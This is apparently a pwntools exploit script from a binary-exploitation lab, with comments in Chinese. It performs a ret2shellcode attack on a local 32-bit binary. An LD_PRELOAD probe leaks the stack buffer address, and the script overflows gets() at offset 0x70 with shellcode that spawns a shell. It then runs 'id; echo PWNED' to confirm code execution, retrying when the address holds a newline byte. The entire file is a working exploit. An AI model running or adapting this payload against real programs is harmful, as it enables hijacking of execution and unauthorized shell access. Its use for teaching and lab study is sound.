#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# 实验2A ret2shellcode —— 把 shellcode 写到可执行区域后劫持 EIP 执行
# 原题环境：.bss 中 buf2=0x804a080 可执行，payload = shellcode + padding + p32(buf2_addr)
# 新环境（Ubuntu 22.04 / glibc 2.35 / 内核 6.x，NX 生效）：.bss 所在 LOAD 段为 RW，不可执行，
#   原 payload 跳 0x804a080 会 SIGSEGV（见 assets/gdb_ret2shellcode_bss_nx.log）。
# 等价复现：本题二进制 GNU_STACK 为 RWE（栈可执行），改为把 shellcode 放在栈上 gets 的 buf 中并跳回 buf；
#   栈地址受 ASLR 随机化，用 32 位 LD_PRELOAD 探针拦截 gets() 打印 buf 的真实地址
#   （等价于原题“已知的可写可执行缓冲区地址”这一前提），不改变题目二进制与程序逻辑。
from pwn import *
import os, sys, time

context(log_level='info', arch='i386', os='linux')
HERE = os.path.dirname(os.path.abspath(__file__))
BIN = os.path.normpath(os.path.join(HERE, '..', 'bin'))
PROBE = os.path.normpath(os.path.join(HERE, '..', 'probe', 'libprobe_gets.so'))
NAME = 'ret2shellcode'

OFFSET = 0x70          # gets(buf) 的 buf 到返回地址偏移（gdb cyclic 验证为 112）
SHELL_CMD = b'id; echo PWNED; pwd; exit'

def main():
    log.info('target   = %s', os.path.join(BIN, NAME))
    log.info('offset   = %#x (%d)', OFFSET, OFFSET)
    log.info('probe    = %s (LD_PRELOAD 拦截 gets，打印栈上 buf 地址)', PROBE)

    sc = asm(shellcraft.sh())
    log.info('shellcode (%d bytes) = %s', len(sc), enhex(sc))
    assert b'\x00' not in sc and b'\n' not in sc

    for attempt in range(6):
        io = process(['./' + NAME], cwd=BIN,
                     env={'LD_PRELOAD': PROBE.encode()}, stderr=STDOUT)
        io.recvuntil(b'gets buffer = ')
        buf = int(io.recvline().strip(), 16)
        log.info('[attempt %d] 栈上 buf 真实地址 = %#x', attempt, buf)
        payload = sc + b'A' * (OFFSET - len(sc)) + p32(buf)
        if b'\n' in p32(buf):
            log.warning('buf 地址含 0x0a 字节，gets 会截断，重试')
            io.close()
            continue
        io.sendline(payload)
        time.sleep(0.3)
        if io.poll() is not None:
            log.warning('跳转失败（进程已退出：%s），重试', io.poll())
            io.close()
            continue
        log.success('EIP 已劫持到可执行栈：%#x', buf)
        io.sendline(SHELL_CMD)
        out = io.recvall(timeout=3)
        sys.stdout.write(out.decode(errors='replace'))
        ok = b'PWNED' in out
        log.success('ret2shellcode（可执行栈等价方案）拿到 shell：%s', ok)
        io.close()
        return 0 if ok else 1
    log.failure('多次尝试仍未成功')
    return 1

if __name__ == '__main__':
    sys.exit(main())
